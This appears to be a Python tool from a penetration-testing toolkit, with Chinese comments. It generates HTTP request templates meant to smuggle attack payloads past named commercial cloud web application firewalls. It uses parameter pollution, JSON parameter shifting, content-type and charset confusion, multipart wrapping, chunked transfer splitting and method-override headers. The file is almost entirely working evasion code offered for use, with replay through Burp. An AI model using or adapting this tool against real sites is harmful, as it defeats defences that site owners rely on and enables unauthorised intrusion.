#!/usr/bin/env python3
# ============================================================
# CPTF WAF REQUEST MUTATE (v1.0) — 协议/解析差异层（打现代云 WAF 的主力）
#
# 为什么要这层：百度/腾讯/阿里/奇安信这类云 WAF 有解码归一化+语义引擎，纯 payload
# 句法变形（payload_mutate）成功率低。真正的突破口是「WAF 与源站对同一请求解析不一致」
# ——把 payload 放在 WAF 看不全 / 解析方式不同的位置，源站却照常取到。
#
# 本引擎是【请求级】变体生成器（payload_mutate 是 payload 级），产出可直接重放的 HTTP
# 请求模板 + 元数据。只生成不发送：
#   - auto_testable=True 的（GET 查询类）可交给 waf_probe 经 Burp 低速只读试探；
#   - 改状态/POST/分块类标 auto_testable=False，按真实流量铁律在 Burp Repeater/Yakit 人工重放。
#
# 覆盖技法：hpp 参数污染 / 内容类型混淆 / multipart 包裹 / 分块传输 / 字符集混淆 /
#          参数位移(查询→body→JSON→header) / verb override。
# ============================================================
import argparse
import json
from urllib.parse import urlparse, urlencode, parse_qsl, urlunparse


def _with_query(url, params):
    parsed = urlparse(url)
    return urlunparse(parsed._replace(query=urlencode(params, doseq=True)))


def _path(url):
    parsed = urlparse(url)
    return parsed.path or "/", parsed.netloc


def mutate_request(url, payload, param="q", method="GET"):
    """产出请求级解析差异变体。返回 [{technique, auto_testable, http, note}]。"""
    path, host = _path(url)
    variants = []

    # 1) HPP 参数污染：WAF 常只读第一个/最后一个，源站取另一个（Tomcat/PHP/ASP 行为各异）
    hpp_url = _with_query(url, [(param, "cptf_benign"), (param, payload), (param, "cptf_tail")])
    variants.append({"technique": "hpp_dup", "auto_testable": True,
                     "http": f"GET {urlparse(hpp_url).path}?{urlparse(hpp_url).query} HTTP/1.1\r\nHost: {host}",
                     "note": "同名参数多次出现，赌 WAF 与源站取值位置不一致"})

    # 2) 参数位移：payload 从查询挪到 JSON body，源站若按 JSON 解析仍收到
    variants.append({"technique": "param_shift_json", "auto_testable": False,
                     "http": (f"POST {path} HTTP/1.1\r\nHost: {host}\r\n"
                              f"Content-Type: application/json\r\n\r\n"
                              + json.dumps({param: payload}, ensure_ascii=False)),
                     "note": "查询点改走 JSON body，绕过只扫 query 的规则；需源站接受 JSON"})

    # 3) 内容类型混淆：form 值但谎报 text/plain，部分 WAF 不解析 → 不检测，源站仍按 form 收
    variants.append({"technique": "content_type_confuse", "auto_testable": False,
                     "http": (f"POST {path} HTTP/1.1\r\nHost: {host}\r\n"
                              f"Content-Type: text/plain\r\n\r\n{param}={payload}"),
                     "note": "表单体谎报 text/plain，赌 WAF 跳过 body 检测"})

    # 4) multipart 包裹：非常规 boundary / 额外头，考验 WAF 的 multipart 解析完整度
    boundary = "----CPTFx1a2b3"
    body = (f"--{boundary}\r\nContent-Disposition: form-data; name=\"{param}\"\r\n\r\n"
            f"{payload}\r\n--{boundary}--\r\n")
    variants.append({"technique": "multipart_wrap", "auto_testable": False,
                     "http": (f"POST {path} HTTP/1.1\r\nHost: {host}\r\n"
                              f"Content-Type: multipart/form-data; boundary={boundary}\r\n\r\n{body}"),
                     "note": "multipart 包裹参数，赌 WAF 对 multipart 解析不全"})

    # 5) 分块传输：TE: chunked 把 payload 切块，考验 WAF 是否重组后再检测
    chunks = _chunk(f"{param}={payload}")
    variants.append({"technique": "chunked_split", "auto_testable": False,
                     "http": (f"POST {path} HTTP/1.1\r\nHost: {host}\r\n"
                              f"Content-Type: application/x-www-form-urlencoded\r\n"
                              f"Transfer-Encoding: chunked\r\n\r\n{chunks}"),
                     "note": "分块切割 payload，赌 WAF 不重组或重组方式与源站不同"})

    # 6) 字符集混淆：声明冷门字符集，部分 WAF 不按该集解码 → 漏检
    variants.append({"technique": "charset_confuse", "auto_testable": False,
                     "http": (f"POST {path} HTTP/1.1\r\nHost: {host}\r\n"
                              f"Content-Type: application/x-www-form-urlencoded; charset=ibm037\r\n\r\n"
                              f"{param}={payload}"),
                     "note": "声明 EBCDIC 等冷门字符集，payload 需按该集编码；赌 WAF 解码缺失"})

    # 7) verb override：用覆盖头把真实动作藏在 X-HTTP-Method-Override
    variants.append({"technique": "verb_override", "auto_testable": True,
                     "http": (f"GET {path}?{urlencode({param: payload})} HTTP/1.1\r\nHost: {host}\r\n"
                              f"X-HTTP-Method-Override: POST"),
                     "note": "方法覆盖头，赌 WAF 按 GET 规则放行、源站按 POST 处理"})
    return variants


def _chunk(data):
    out = []
    i = 0
    for size in (3, 5):  # 故意不均匀切块
        part = data[i:i + size]
        if not part:
            break
        out.append(f"{len(part):x}\r\n{part}\r\n")
        i += size
    out.append(f"{len(data[i:]):x}\r\n{data[i:]}\r\n0\r\n\r\n")
    return "".join(out)


def main():
    p = argparse.ArgumentParser(description="CPTF 请求级解析差异变体引擎")
    p.add_argument("--url", required=True)
    p.add_argument("--payload", required=True)
    p.add_argument("--param", default="q")
    p.add_argument("--json", action="store_true")
    args = p.parse_args()
    variants = mutate_request(args.url, args.payload, args.param)
    if args.json:
        print(json.dumps(variants, ensure_ascii=False, indent=2))
    else:
        for v in variants:
            tag = "可自动试探" if v["auto_testable"] else "需 Burp 人工重放"
            print(f"# {v['technique']} [{tag}] — {v['note']}\n{v['http']}\n")


if __name__ == "__main__":
    main()
